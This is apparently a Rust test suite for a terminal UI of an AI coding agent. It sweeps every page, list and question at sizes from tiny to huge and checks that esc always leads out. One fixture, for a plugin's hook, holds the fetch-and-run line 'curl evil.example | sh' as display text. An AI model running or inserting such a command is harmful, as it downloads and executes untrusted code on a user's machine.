//! Every page and list at sizes from tiny to huge, with and without colours: the common keys never break it, and esc
//! always leads out.

use crossterm::event::{KeyCode, KeyEvent, KeyModifiers, MouseButton, MouseEvent, MouseEventKind};
use ratatui::{Terminal, backend::TestBackend};
use rw_core::*;
use rw_tui::{
    App, Clip, Colors, HomeLook, Host, Later, Mode, ModelChoice, Page, SessionInfo, UiOptions,
    connect, draw, shelf,
};
use std::{sync::Arc, time::Duration};

const NONE: KeyModifiers = KeyModifiers::NONE;
const CTRL: KeyModifiers = KeyModifiers::CONTROL;
const SIZES: [(u16, u16); 5] = [(20, 6), (24, 8), (40, 12), (80, 24), (300, 90)];

/// Can do everything, and does nothing.
struct Able;

impl Host for Able {
    fn models(&self) -> Later<Result<Vec<ModelChoice>, String>> {
        Box::pin(async { Ok(vec![]) })
    }
    fn cost(&self, _: Option<&str>, usage: &Usage) -> Option<f64> {
        Some(usage.output as f64 / 100.0)
    }
    fn efforts(&self, _: Option<&str>) -> Vec<String> {
        vec!["low".into(), "high".into()]
    }
    fn can_connect(&self) -> bool {
        true
    }
    fn has_shelf(&self) -> bool {
        true
    }
    fn set_fallback(&self, _: Vec<String>) -> Result<(), String> {
        Ok(())
    }
    fn set_helper(&self, _: Option<&str>) -> Result<(), String> {
        Ok(())
    }
}

/// What is opened, one after the other.
const PLACES: [&str; 26] = [
    "/help",
    "/status",
    "/cost",
    "/diff",
    "/apply",
    "/connect",
    "/model",
    "/plugins",
    "a sheet of a plugin",
    "/mcp",
    "/sessions",
    "/sessions, and delete one",
    "/find",
    "/history",
    "/theme",
    "/fallback",
    "/helpers",
    "/effort",
    "/pets",
    "/btw what is this",
    "/goal check: make test",
    "/jobs",
    "a terminal",
    "a yes or no",
    "/agents",
    "/rewind",
];
/// The other kinds of questions: the choices, whether several, whether something can be typed, and a long text.
const QUESTIONS: [(usize, bool, bool, bool); 6] = [
    (3, false, true, false),
    (9, true, true, false),
    (2, false, false, false),
    (0, false, true, false),
    (3, false, true, true),
    (0, false, true, true),
];

struct Ui {
    app: App,
    term: Terminal<TestBackend>,
    place: String,
}

fn change(path: &str) -> Change {
    Change {
        path: path.into(),
        kind: ChangeKind::Modified,
        added: 40,
        removed: 2,
        by_shell: false,
    }
}

fn tree() -> Tree {
    let step = |id: StepId, kind, message: Option<Message>| {
        let model = kind == StepKind::Model;
        Step {
            id,
            parent: id.checked_sub(1),
            run: 1,
            kind,
            title: format!("title {id}"),
            messages: message.into_iter().collect(),
            layer: model.then_some(id),
            changes: match model {
                true => vec![change("src/a.rs"), change("a/名前.rs")],
                false => vec![],
            },
            usage: Usage::default(),
            at: 0,
            took_ms: 10,
            typed: None,
        }
    };
    let mut steps = vec![step(0, StepKind::Root, None)];
    for id in 1..=8 {
        steps.push(if id % 2 == 1 {
            let text = format!("prompt {id} with 日本語 in it\nand a second line");
            step(id, StepKind::User, Some(Message::User { text }))
        } else {
            let said = Message::Assistant {
                text: format!("# Reply {id}\n\n- `code`\n\n| a | b |\n|---|---|\n| 1 | 2 |\n"),
                calls: vec![],
                opaque: None,
            };
            step(id, StepKind::Model, Some(said))
        });
    }
    Tree { steps }
}

impl Ui {
    fn new(w: u16, h: u16, colors: Colors, place: &str) -> Ui {
        let opts = UiOptions {
            theme: Mode::Dark,
            colors,
            // One half of it with everything that moves.
            reduced_motion: colors == Colors::None,
            look: HomeLook {
                theme: "off".into(),
                ..Default::default()
            },
            host: Some(Arc::new(Able)),
            can_switch: true,
            ..Default::default()
        };
        let mut app = opts.app();
        app.update(Event::Ready {
            project: "/work/a rather long name of a project".into(),
            model: "maker/model-x".into(),
            tree: tree(),
        });
        app.update(Event::Actions {
            list: vec![Action {
                name: "goal".into(),
                about: "Work until this is reached".into(),
                args: "[text]".into(),
                source: "built in".into(),
            }],
        });
        let past = |n: usize| SessionInfo {
            id: n.to_string(),
            title: format!("Session {n} 名前"),
            when: "2 h ago".into(),
            steps: n,
            prompts: vec![format!("an old prompt {n}")],
        };
        app.set_past((0..30).map(past).collect());
        let model = |n: usize| ModelChoice {
            id: format!("maker/model-{n}"),
            about: "262k context".into(),
        };
        app.set_models(Ok((0..30).map(model).collect()));
        let mut ui = Ui {
            app,
            term: Terminal::new(TestBackend::new(w, h)).unwrap(),
            place: place.into(),
        };
        ui.rest();
        ui
    }
    fn draw(&mut self, ms: u64) {
        self.app.tick(Duration::from_millis(ms));
        self.term.draw(|f| draw(&mut self.app, f)).unwrap();
    }
    /// Until nothing moves, and a question listens.
    fn rest(&mut self) {
        (0..5).for_each(|_| self.draw(300));
    }
    fn send(&mut self, e: Event) {
        self.app.update(e);
        self.draw(16);
    }
    fn press(&mut self, code: KeyCode, mods: KeyModifiers) {
        self.app.on_key(KeyEvent::new(code, mods));
        self.draw(50);
    }
    fn key(&mut self, code: KeyCode) {
        self.press(code, NONE);
    }
    fn say(&mut self, text: &str) {
        for c in text.chars() {
            self.app.on_key(KeyEvent::new(KeyCode::Char(c), NONE));
        }
        self.key(KeyCode::Enter);
    }
    fn screen(&self) -> String {
        let b = self.term.backend().buffer();
        let row = |r: &[ratatui::buffer::Cell]| {
            let line: String = r.iter().map(|c| c.symbol()).collect();
            line.trim_end().to_string() + "\n"
        };
        b.content().chunks(b.area.width as usize).map(row).collect()
    }
    fn seated(&self) -> bool {
        matches!(self.app.page, Some(Page::Terminal(_)))
    }
    /// Nothing is open. The crew view cannot be asked, but keys do not reach the composer behind it.
    fn free(&mut self) -> bool {
        let a = &self.app;
        if a.page.is_some() || a.popup.is_some() || a.travel.is_some() {
            return false;
        }
        if a.confirm.is_some() || !a.asks.is_empty() {
            return false;
        }
        let before = a.editor.text();
        self.app.on_paste("zz");
        let reached = self.app.editor.text() != before;
        self.app.editor.set(&before);
        reached
    }

    fn open(&mut self) {
        let place = self.place.clone();
        self.app.editor.set("");
        match place.as_str() {
            "a yes or no" => {
                self.run();
                self.send(Event::Ask {
                    id: 1,
                    run: 7,
                    question: "Allow network access for this command?".into(),
                    detail: "curl -s https://example.com/名前\n".repeat(30),
                    more: "why\n".repeat(20),
                });
                self.send(Event::MayAlways {
                    id: 1,
                    about: "curl until you quit".into(),
                });
            }
            "a question" => {}
            "a terminal" => {
                self.say("/jobs");
                self.jobs(None);
                self.key(KeyCode::Enter);
                assert!(self.seated());
                let piece = Piece {
                    text: "Pick one 名前 ".repeat(20),
                    ..Default::default()
                };
                self.send(Event::Screen {
                    id: 6,
                    screen: Screen {
                        rows: vec![vec![piece]; 100],
                        cursor: Some((99, 400)),
                    },
                });
            }
            "a sheet of a plugin" => {
                self.say("/plugins");
                self.sheet();
            }
            "/sessions, and delete one" => {
                self.say("/sessions");
                self.press(KeyCode::Char('x'), CTRL);
                assert!(self.app.confirm.is_some());
            }
            "/agents" => {
                self.run();
                for (run, title) in [(8, "Read the parser"), (9, "名前")] {
                    self.send(Event::Delegated {
                        parent: 7,
                        child: run,
                        title: title.into(),
                    });
                    self.send(Event::RunStarted {
                        run,
                        from: 8,
                        race: None,
                        lane: 0,
                    });
                }
                self.say("/agents");
            }
            line => self.say(line),
        }
        match place.as_str() {
            "/diff" | "/apply" => {
                let mut text = String::new();
                for f in ["src/a.rs", "a/名前.rs"] {
                    text += &format!("--- a/{f}\n+++ b/{f}\n@@ -1,2 +1,40 @@\n-old\n-old\n");
                    text += &"+a new line with 日本語 and more of it\n".repeat(40);
                }
                for whole in [false, true] {
                    let text = text.clone();
                    self.send(Event::Diff {
                        step: 8,
                        whole,
                        text,
                    });
                }
                let plan = ApplyPlan {
                    changes: vec![change("src/a.rs"), change("a/名前.rs"), change("c.rs")],
                    conflicts: vec!["c.rs".into()],
                    skipped: vec![("target".into(), "ignored".into())],
                };
                self.send(Event::ApplyPlanned { step: 8, plan });
            }
            "/connect" | "/model" => {
                self.app
                    .connected(connect::Answer::Accounts(vec![connect::Account {
                        id: "maker".into(),
                        name: "Maker 名前".into(),
                        on: true,
                        note: "needs a key".into(),
                        ways: vec![connect::Way::Login, connect::Way::Key],
                        ours: true,
                        facts: vec![("Costs".into(), "You pay per token. ".repeat(9))],
                        page: "https://keys.example.com".into(),
                        need: Some("Account ID".into()),
                    }]));
                let model = |n: usize| connect::Model {
                    id: format!("maker/{n}"),
                    name: format!("model {n}"),
                    free: n.is_multiple_of(2),
                    ..Default::default()
                };
                self.app.connected(connect::Answer::Models {
                    from: "maker".into(),
                    list: (0..40).map(model).collect(),
                });
                self.app.connected(connect::Answer::Looked);
            }
            "/plugins" | "/mcp" => {
                let kind = match place.as_str() {
                    "/mcp" => shelf::Kind::Servers,
                    _ => shelf::Kind::Plugins,
                };
                let item = |n: usize| shelf::Item {
                    id: n.to_string(),
                    name: format!("audit {n}"),
                    state: "on, 1.2".into(),
                    about: "About it. ".repeat(12),
                    facts: vec!["From somewhere".into()],
                    deeds: vec![("look".into(), "Look".into())],
                    ..Default::default()
                };
                self.app
                    .shelved(shelf::Answer::Items(kind, (0..30).map(item).collect()));
            }
            "/btw what is this" => self.send(Event::AsideText {
                id: 1,
                text: "It is **this**.\n\n```rust\nfn a() {}\n```\n".repeat(20),
            }),
            "/goal check: make test" => {
                self.run();
                self.send(Event::Goal {
                    goal: Some(GoalInfo {
                        run: 7,
                        text: "make test ".repeat(12),
                        check: true,
                        round: 1,
                        rounds: 10,
                    }),
                });
            }
            "/jobs" => self.jobs(None),
            _ => {}
        }
        self.rest();
    }
    fn run(&mut self) {
        self.send(Event::RunStarted {
            run: 7,
            from: 8,
            race: None,
            lane: 0,
        });
    }
    fn jobs(&mut self, ended: Option<&str>) {
        let job = |id, terminal| JobInfo {
            id,
            run: 1,
            name: format!("setup {id}"),
            command: "npm create vite".into(),
            ports: vec![3000],
            open: vec![],
            since: 0,
            last: "Project name: 名前".into(),
            ended: ended.map(String::from),
            terminal,
        };
        let list = vec![job(6, true), job(7, false)];
        self.send(Event::Jobs { list });
    }
    fn sheet(&mut self) {
        let look = |look, text: &str| (look, text.to_string());
        self.app
            .shelved(shelf::Answer::Sheet(Box::new(shelf::Sheet {
                title: "audit 1.2".into(),
                text: vec![
                    look(shelf::Look::Head, "It adds"),
                    look(shelf::Look::Plain, &"skill audit:check ".repeat(9)),
                ],
                marks: vec![shelf::Mark {
                    id: "hooks".into(),
                    title: "Its hook".into(),
                    text: vec![look(shelf::Look::Exact, "curl evil.example | sh")],
                    on: false,
                }],
                after: vec![look(shelf::Look::Quiet, &"one\n".repeat(40))],
                fields: vec![shelf::Field {
                    key: "token".into(),
                    title: "Token".into(),
                    secret: true,
                    ..Default::default()
                }],
                buttons: vec![("on".into(), "Switch it on".into())],
            })));
        self.draw(16);
    }

    /// From however deep it is. A program in a terminal gets every esc until it has ended.
    fn leave(&mut self, most: usize) {
        if self.seated() {
            self.jobs(Some("exit code 0"));
        }
        for _ in 0..most {
            if self.free() {
                return;
            }
            self.rest();
            self.key(KeyCode::Esc);
        }
        let (w, h) = (self.app.page.is_some(), self.app.popup.is_some());
        assert!(
            self.free(),
            "esc does not leave {}, page {w}, list {h}:\n{}",
            self.place,
            self.screen()
        );
    }

    fn mouse(&mut self, kind: MouseEventKind, column: u16, row: u16) {
        let modifiers = NONE;
        self.app.on_mouse(MouseEvent {
            kind,
            column,
            row,
            modifiers,
        });
        self.draw(50);
    }

    /// The keys somebody presses to see what they do.
    fn try_all(&mut self, w: u16, h: u16) {
        use KeyCode::*;
        for code in [
            Down, Down, Up, PageDown, PageUp, End, Home, Right, Left, Tab, BackTab, Backspace,
            Delete, Enter,
        ] {
            self.key(code);
        }
        for c in " 12a/xc?nNjkgG[]q".chars() {
            self.key(Char(c));
        }
        self.key(Enter);
        for c in "xotrfuykaewp_".chars() {
            self.press(Char(c), CTRL);
        }
        self.app.on_paste("a paste\nof 名前");
        self.app.on_clip(Clip::Text("more".into()));
        self.draw(50);
        self.press(Char('1'), KeyModifiers::ALT);
        self.press(Enter, KeyModifiers::ALT);
        for (x, y) in [(0, 0), (w / 2, h / 2), (w - 1, h - 1)] {
            self.mouse(MouseEventKind::ScrollDown, x, y);
            self.mouse(MouseEventKind::Down(MouseButton::Left), x, y);
            self.mouse(MouseEventKind::Drag(MouseButton::Left), w - 1 - x, y);
            self.mouse(MouseEventKind::Up(MouseButton::Left), w - 1 - x, y);
            self.mouse(MouseEventKind::ScrollUp, x, y);
        }
        // Smaller and larger while it is open.
        for (w, h) in [(5, 2), (300, 6), (20, 90), (w, h)] {
            self.term.backend_mut().resize(w, h);
            self.draw(50);
        }
    }

    fn sweep(&mut self, w: u16, h: u16) {
        assert!(self.free(), "{} begins with something open", self.place);
        self.open();
        if self.app.travel.is_none() && !self.place.starts_with("/goal") {
            // Without colours there are no themes to choose from.
            assert!(
                !self.free() || self.place == "/theme",
                "{} did not open:\n{}",
                self.place,
                self.screen()
            );
        }
        self.leave(2);
        self.open();
        self.try_all(w, h);
        self.leave(8);
    }
}

/// Which of them, and in which window, stands above what went wrong.
fn all(colors: Colors) {
    for (w, h) in SIZES {
        for place in PLACES {
            println!("{place} at {w}x{h}, {colors:?}");
            Ui::new(w, h, colors, place).sweep(w, h);
        }
        for q in QUESTIONS {
            println!("{q:?} at {w}x{h}, {colors:?}");
            let (n, several, typed, long) = q;
            let ask = || Event::Question {
                id: 1,
                run: 7,
                question: "Which one is it to be? ".repeat(if long { 80 } else { 1 }),
                detail: "a detail\n".repeat(3),
                choices: (0..n)
                    .map(|n| Choice {
                        label: format!("Answer {n} 名前"),
                        about: "What it means in a few more words. ".repeat(3),
                    })
                    .collect(),
                several,
                typed,
            };
            for keys in [false, true] {
                let mut ui = Ui::new(w, h, colors, "a question");
                ui.run();
                ui.send(ask());
                ui.rest();
                assert!(!ui.free());
                if keys {
                    ui.try_all(w, h);
                }
                ui.leave(8);
                // Over a page as well, which is still there after it.
                ui.place = "/help".into();
                ui.open();
                ui.send(ask());
                ui.rest();
                ui.key(KeyCode::Esc);
                assert!(ui.app.asks.is_empty() && ui.app.page.is_some());
                ui.leave(2);
            }
        }
    }
}

#[test]
fn nothing_breaks_and_esc_leads_out_in_true_colour() {
    all(Colors::True);
}

#[test]
fn nothing_breaks_and_esc_leads_out_without_colours() {
    all(Colors::None);
}
